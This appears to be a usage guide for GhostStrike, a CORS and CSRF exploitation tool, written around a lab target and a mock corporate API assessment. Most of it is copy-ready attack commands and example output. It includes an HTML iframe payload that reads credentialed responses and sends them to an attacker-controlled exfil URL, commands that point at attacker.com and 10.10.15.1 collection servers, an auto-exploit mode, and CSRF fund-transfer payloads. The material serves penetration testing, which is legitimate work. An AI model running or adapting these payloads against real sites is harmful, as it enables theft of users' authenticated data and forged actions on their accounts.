# GhostStrike - Scan → Identify → Choose Attack Workflow

## 🎯 NEW ENHANCED WORKFLOW

GhostStrike now shows you **exactly what vulnerabilities exist** and **which attacks are available** for each one. You scan first, then choose your attack type based on what was found!

---

## ⚡ THE NEW PROCESS

### Step 1: Scan to Identify Vulnerabilities

```bash
ghoststrike --scan -u https://cors-misconfigs.htb/profile.php -v
```

### Step 2: Review Findings

GhostStrike shows you:
- ✅ What vulnerabilities were found
- ✅ Severity level (High/Medium)
- ✅ Credentials allowed (Yes/No)
- ✅ **Available attack types** for each vuln
- ✅ **Recommended commands** to exploit

### Step 3: Choose Your Attack

Based on the scan results, use the specific --generate command:

```bash
# If scan found: Arbitrary Origin Reflection
ghoststrike --generate cors-exfil \
  -t https://cors-misconfigs.htb/profile.php \
  -e https://10.10.15.1:4443/log \
  --server --ssl --port 4443

# If scan found: Null Origin Trust
ghoststrike --generate cors-null \
  -t https://cors-misconfigs.htb/profile.php \
  -e https://10.10.15.1:4443/log \
  --server --ssl --port 4443

# If scan found: Wildcard CORS
ghoststrike --generate cors-wildcard \
  -t https://cors-misconfigs.htb/profile.php \
  -e https://10.10.15.1:4443/log \
  --server --ssl --port 4443
```

---

## 📊 COMPLETE EXAMPLE OUTPUT

### Your Command:
```bash
ghoststrike --scan -u https://cors-misconfigs.htb/profile.php -v
```

### What You See:

```
============================================================
CORS VULNERABILITY SCAN
============================================================

[*] Target: https://cors-misconfigs.htb/profile.php

[*] Testing arbitrary origin reflection...
    Testing origin: https://evil.com
    Access-Control-Allow-Origin: https://evil.com
    Access-Control-Allow-Credentials: true
[!] VULNERABLE: Arbitrary Origin Reflection

[*] Testing null origin trust...
    Testing origin: null
    Access-Control-Allow-Origin: null
    Access-Control-Allow-Credentials: true
[!] VULNERABLE: Null Origin Trust

[*] Testing wildcard origin...
    No wildcard detected

[*] Testing prefix/suffix matching...
    No pattern matching vulnerabilities

============================================================
SCAN RESULTS
============================================================

[!] Found 2 vulnerability(ies):

[1] Arbitrary Origin Reflection
    Severity: High
    Credentials: True
    Test Origin: https://evil.com
    Details: Origin https://evil.com is reflected in Access-Control-Allow-Origin
    Available Attacks:
      → CORS Arbitrary Origin (cors-exfil)
      → Full data exfiltration with credentials
      → CSRF token bypass via CORS

[2] Null Origin Trust
    Severity: High
    Credentials: True
    Test Origin: null
    Details: Origin null is explicitly trusted
    Available Attacks:
      → CORS Null Origin (cors-null)
      → Sandboxed iframe exploitation
      → Credential-based data theft

============================================================
EXPLOITATION OPTIONS
============================================================

Option 1: Auto-exploit (recommended)
  ghoststrike --scan -u https://cors-misconfigs.htb/profile.php \
    --auto-exploit -e <exfil-url> \
    --server --ssl --port 4443

Option 2: Choose specific attack
  # Arbitrary Origin Reflection
  ghoststrike --generate cors-exfil \
    -t https://cors-misconfigs.htb/profile.php \
    -e <exfil-url> \
    --element-id <optional> \
    --server --ssl --port 4443

  # Null Origin Trust
  ghoststrike --generate cors-null \
    -t https://cors-misconfigs.htb/profile.php \
    -e <exfil-url> \
    --element-id <optional> \
    --server --ssl --port 4443
```

---

## 🎯 WORKFLOW OPTIONS

### Workflow A: Scan → Auto-Exploit (Fastest)

```bash
# Tool automatically picks best attack
ghoststrike --scan -u https://cors-misconfigs.htb/profile.php \
  --auto-exploit -e https://10.10.15.1:4443/log \
  --server --ssl --port 4443
```

**Use when:** You want the fastest exploitation

### Workflow B: Scan → Choose Specific Attack (Control)

```bash
# Step 1: Scan to see what's vulnerable
ghoststrike --scan -u https://cors-misconfigs.htb/profile.php -v

# Step 2: Review the "Available Attacks" section

# Step 3: Choose the attack you want
ghoststrike --generate cors-exfil \
  -t https://cors-misconfigs.htb/profile.php \
  -e https://10.10.15.1:4443/log \
  --element-id userData \
  --server --ssl --port 4443
```

**Use when:** You want to pick a specific attack type

### Workflow C: Scan → Review → Generate Later

```bash
# Scan and save results
ghoststrike --scan -u https://cors-misconfigs.htb/profile.php -v > scan_results.txt

# Review at your leisure
cat scan_results.txt

# Generate exploit when ready
ghoststrike --generate cors-null \
  -t https://cors-misconfigs.htb/profile.php \
  -e https://10.10.15.1:4443/log \
  -o exploit.html
```

**Use when:** You're documenting findings for a report

---

## 🎓 VULNERABILITY → ATTACK MAPPING

### Finding: Arbitrary Origin Reflection

**What it means:**
- Server reflects ANY origin in CORS headers
- Credentials are allowed
- High severity

**Available Attacks:**
```bash
# Primary: CORS data exfiltration
ghoststrike --generate cors-exfil \
  -t <target> -e <exfil> --server --ssl --port 4443

# Advanced: CSRF token bypass
ghoststrike --generate csrf-bypass \
  -t <action-url> \
  --csrf-endpoint <token-page> \
  --token-id csrf_token \
  --username attacker
```

### Finding: Null Origin Trust

**What it means:**
- Server trusts `Origin: null`
- Can be exploited via sandboxed iframe
- High severity

**Available Attacks:**
```bash
# Null origin exploitation
ghoststrike --generate cors-null \
  -t <target> -e <exfil> --server --ssl --port 4443
```

**Generated Payload:**
```html
<iframe sandbox="allow-scripts allow-top-navigation" 
        src="data:text/html,<script>
  var xhr = new XMLHttpRequest();
  xhr.open('GET', '<target>', true);
  xhr.withCredentials = true;
  xhr.onload = () => {
    location = '<exfil>?data=' + btoa(xhr.response);
  };
  xhr.send();
</script>"></iframe>
```

### Finding: Wildcard Origin

**What it means:**
- Server uses `Access-Control-Allow-Origin: *`
- Usually for internal/unauthenticated endpoints
- Medium severity

**Available Attacks:**
```bash
# Internal network exploitation
ghoststrike --generate cors-wildcard \
  -t http://192.168.1.50/api \
  -e <exfil> \
  --server --ssl --port 4443

# Network scanning (discover hosts)
ghoststrike --interactive
# Select: 8 (Network Scanner)
```

### Finding: Improper Whitelist

**What it means:**
- Server checks origin with postfix/prefix
- Can be bypassed with matching domain
- High severity

**Available Attacks:**
```bash
# Host on matching domain
ghoststrike --generate cors-exfil \
  -t <target> -e <exfil> --server --ssl --port 4443

# Example: If target is *.example.com
# Host on: attackerexample.com or example.com.attacker.com
```

---

## 🚀 ALL GENERATE OPTIONS

### CSRF Attacks

```bash
# Basic CSRF (GET)
ghoststrike --generate csrf-get \
  -t https://target.com/action \
  -p "user=admin,action=promote" \
  --server --port 8000

# Basic CSRF (POST)
ghoststrike --generate csrf-post \
  -t https://target.com/transfer \
  -p "to=attacker,amount=1000" \
  --server --port 8000

# CSRF Token Bypass
ghoststrike --generate csrf-bypass \
  -t https://target.com/admin/action \
  --csrf-endpoint https://target.com/profile \
  --token-id csrf_token \
  --username attacker \
  --server --port 8000
```

### CORS Attacks

```bash
# Arbitrary Origin (most common)
ghoststrike --generate cors-exfil \
  -t https://target.com/api/data \
  -e https://attacker.com/log \
  --element-id userData \
  --server --ssl --port 4443

# Null Origin
ghoststrike --generate cors-null \
  -t https://target.com/api/data \
  -e https://attacker.com/log \
  --element-id secretData \
  --server --ssl --port 4443

# Wildcard (Internal)
ghoststrike --generate cors-wildcard \
  -t http://192.168.1.100/admin \
  -e https://attacker.com/log \
  --server --ssl --port 4443
```

---

## 💡 ADVANCED USAGE

### Scan Multiple Endpoints, Choose Best

```bash
#!/bin/bash
# scan_and_choose.sh

EXFIL="https://10.10.15.1:4443/log"

# Scan multiple endpoints
for endpoint in /api/users /api/profile /admin/data; do
  echo "Scanning: $endpoint"
  ghoststrike --scan -u "https://target.com$endpoint" -v \
    > "scan_$endpoint.txt" 2>&1
done

# Review results
cat scan_*.txt | grep "VULNERABLE"

# Choose and exploit the most critical
ghoststrike --generate cors-exfil \
  -t https://target.com/api/users \
  -e $EXFIL \
  --element-id userData \
  --server --ssl --port 4443
```

### Extract Specific Data Elements

```bash
# Scan first
ghoststrike --scan -u https://app.target.com/api/profile -v

# Found: Arbitrary Origin Reflection

# Extract only sensitive fields
ghoststrike --generate cors-exfil \
  -t https://app.target.com/api/profile \
  -e https://10.10.15.1:4443/log \
  --element-id sensitiveData \
  --server --ssl --port 4443

# Server will only exfiltrate content of element with id="sensitiveData"
```

### Test Multiple Attack Types

```bash
# Scan shows multiple vulnerabilities
ghoststrike --scan -u https://target.com/api

# Test each attack type
ghoststrike --generate cors-exfil -t <target> -e <exfil> -o exploit1.html
ghoststrike --generate cors-null -t <target> -e <exfil> -o exploit2.html

# Serve and test
ghoststrike --server --ssl --port 4443
# Manually copy exploit1.html or exploit2.html when prompted
```

---

## 🔧 BASE64 DECODING FIX

**Issue you had:** `Failed to decode: Invalid base64-encoded string: number of data characters (18549) cannot be 1 more than a multiple of 4`

**Fixed!** GhostStrike now:
- ✅ Automatically fixes base64 padding
- ✅ Shows first 500 characters of large responses
- ✅ Saves full data to ghoststrike_exfil.txt
- ✅ Falls back to raw data if decode fails

**What you'll see now:**
```bash
[+] EXFILTRATED DATA:
<html>
<head>Profile Data</head>
<body>
<div id="userData">
... (18549 total characters)

[*] Full data saved to: ghoststrike_exfil.txt
```

---

## 📋 DECISION TREE

```
Start: Want to exploit CORS/CSRF

├─ Do you know the vulnerability type?
│  │
│  ├─ NO → Scan first
│  │       ghoststrike --scan -u <target> -v
│  │       ↓
│  │       Review "Available Attacks"
│  │       ↓
│  │       Choose specific --generate command
│  │
│  └─ YES → Use --generate directly
│            ghoststrike --generate <type> -t <target> -e <exfil>
│
└─ Want fastest exploitation?
   │
   └─ YES → Use --auto-exploit
             ghoststrike --scan -u <target> \
               --auto-exploit -e <exfil> \
               --server --ssl --port 4443
```

---

## 🎯 REAL-WORLD EXAMPLE

### Scenario: API Security Assessment

**Target:** Company API at `https://api.company.com`

#### Phase 1: Discovery & Scanning

```bash
# Scan main API endpoints
ghoststrike --scan -u https://api.company.com/v1/users \
  -H "Authorization: Bearer token123" -v

ghoststrike --scan -u https://api.company.com/v1/profile \
  -H "Authorization: Bearer token123" -v

ghoststrike --scan -u https://api.company.com/admin/settings \
  -H "Authorization: Bearer token123" -v
```

**Results:**
```
/v1/users → Arbitrary Origin Reflection (High)
/v1/profile → Null Origin Trust (High)
/admin/settings → Wildcard Origin (Medium)
```

#### Phase 2: Exploitation

```bash
# Exploit highest severity first
ghoststrike --generate cors-exfil \
  -t https://api.company.com/v1/users \
  -e https://10.10.15.1:4443/log \
  -H "Authorization: Bearer token123" \
  --element-id userList \
  --server --ssl --port 4443

# Deliver to victim: https://10.10.15.1:4443/exploit
```

#### Phase 3: Data Collection

```bash
# Monitor console
[+] EXFILTRATED DATA:
<ul id="userList">
  <li>admin@company.com</li>
  <li>user1@company.com</li>
  ...
</ul>

[*] Full data saved to: ghoststrike_exfil.txt
```

#### Phase 4: Documentation

```bash
# Save scan results
ghoststrike --scan -u https://api.company.com/v1/users \
  -H "Authorization: Bearer token123" -v \
  > evidence_users_api.txt

# Save exploit
ghoststrike --generate cors-exfil \
  -t https://api.company.com/v1/users \
  -e https://10.10.15.1:4443/log \
  --element-id userList \
  -o evidence_exploit.html

# Include in report:
# - Scan results (evidence_users_api.txt)
# - Exploit code (evidence_exploit.html)
# - Exfiltrated data (ghoststrike_exfil.txt)
# - Screenshots of attack
```

---

## 📊 COMMAND CHEAT SHEET

### Scanning
```bash
# Basic scan
ghoststrike --scan -u <target>

# With auth
ghoststrike --scan -u <target> -c "session=xxx" -H "Auth: Bearer token"

# Verbose
ghoststrike --scan -u <target> -v
```

### After Scan: Choose Attack
```bash
# Arbitrary Origin
--generate cors-exfil -t <target> -e <exfil>

# Null Origin
--generate cors-null -t <target> -e <exfil>

# Wildcard
--generate cors-wildcard -t <target> -e <exfil>

# CSRF GET
--generate csrf-get -t <target> -p "key=val"

# CSRF POST
--generate csrf-post -t <target> -p "key=val"

# CSRF Bypass
--generate csrf-bypass -t <action> --csrf-endpoint <page> --token-id <id> --username <user>
```

### Common Options
```bash
# Save to file
-o exploit.html

# Extract element
--element-id userData

# Start server
--server --ssl --port 4443
```

---

## 🎉 SUMMARY

### What Changed

**Before:**
- Scan showed vulnerabilities
- You had to remember which exploit to use
- No clear guidance on attack selection

**After:**
- ✅ Scan shows vulnerabilities
- ✅ Lists available attacks for each
- ✅ Provides exact commands to use
- ✅ Clear recommendation for each finding
- ✅ Fixed base64 decoding issues

### The New Workflow

```bash
# 1. Scan to identify
ghoststrike --scan -u <target> -v

# 2. Review findings and available attacks

# 3. Choose your attack based on scan results
ghoststrike --generate <attack-type> \
  -t <target> -e <exfil> \
  --server --ssl --port 4443

# OR use auto-exploit for fastest results
ghoststrike --scan -u <target> \
  --auto-exploit -e <exfil> \
  --server --ssl --port 4443
```

### Key Features

1. ✅ **Detailed Scan Results** - Shows exactly what's vulnerable
2. ✅ **Available Attacks** - Lists all possible attacks for each vuln
3. ✅ **Recommended Commands** - Copy-paste ready commands
4. ✅ **Multiple Options** - Auto-exploit or manual selection
5. ✅ **Fixed Base64** - No more decoding errors
6. ✅ **Better Output** - Truncated display, full file save

---

**Ghost Ops Security - GhostStrike v1.0.0**  
*Scan → Identify → Choose → Exploit*

**Now you can see exactly what's vulnerable and which attack to use!** 🎯